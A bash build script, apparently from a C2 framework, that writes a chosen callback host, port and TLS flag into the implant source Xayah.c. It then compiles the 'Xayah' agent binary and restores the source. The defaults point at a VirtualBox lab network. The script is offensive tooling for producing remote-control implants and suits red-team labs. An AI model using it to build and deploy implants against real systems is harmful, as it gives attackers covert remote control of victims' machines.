#!/usr/bin/env bash
# Build Xayah.x64.bin with a patched C2 (then restore Xayah.c).
#
# Env (defaults = VirtualBox NAT → host gateway):
#   C2_HOST=10.0.2.2
#   C2_PORT=40056
#   C2_HTTPS=1          # 1 = TLS, 0 = HTTP
#
# Example (FROST / host-only lab):
#   C2_HOST=10.10.10.1 C2_PORT=4433 C2_HTTPS=1 ./scripts/build-lab-agent.sh
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
CFG="$ROOT/agent/Source/Xayah.c"
BAK="$CFG.labbak"
VENV="${ROOT}/.venv/bin"

C2_HOST="${C2_HOST:-10.0.2.2}"
C2_PORT="${C2_PORT:-40056}"
C2_HTTPS="${C2_HTTPS:-1}"

if [[ "$C2_HTTPS" == "1" || "$C2_HTTPS" == "true" || "$C2_HTTPS" == "yes" ]]; then
  C2_SECURE="TRUE"
  C2_SCHEME="https"
else
  C2_SECURE="FALSE"
  C2_SCHEME="http"
fi

patch_cfg() {
  cp -a "$CFG" "$BAK"
  sed -i \
    -e "s|WSTRING( L\"127.0.0.1\" )|WSTRING( L\"${C2_HOST}\" )|" \
    -e "s/Instance->Config.Hosts->Port          = 8080;/Instance->Config.Hosts->Port          = ${C2_PORT};/" \
    -e "s/Instance->Config.Hosts->Secure        = FALSE;/Instance->Config.Hosts->Secure        = ${C2_SECURE};/" \
    "$CFG"
}

restore_cfg() {
  if [[ -f "$BAK" ]]; then
    mv -f "$BAK" "$CFG"
  fi
}

trap restore_cfg EXIT
patch_cfg
PATH="${VENV}:$PATH"
make -C "$ROOT/agent" x64
restore_cfg
trap - EXIT
echo "[+] Lab agent: $ROOT/agent/Bin/Xayah.x64.{bin,exe}"
echo "[+] C2 ${C2_SCHEME}://${C2_HOST}:${C2_PORT}/xayah"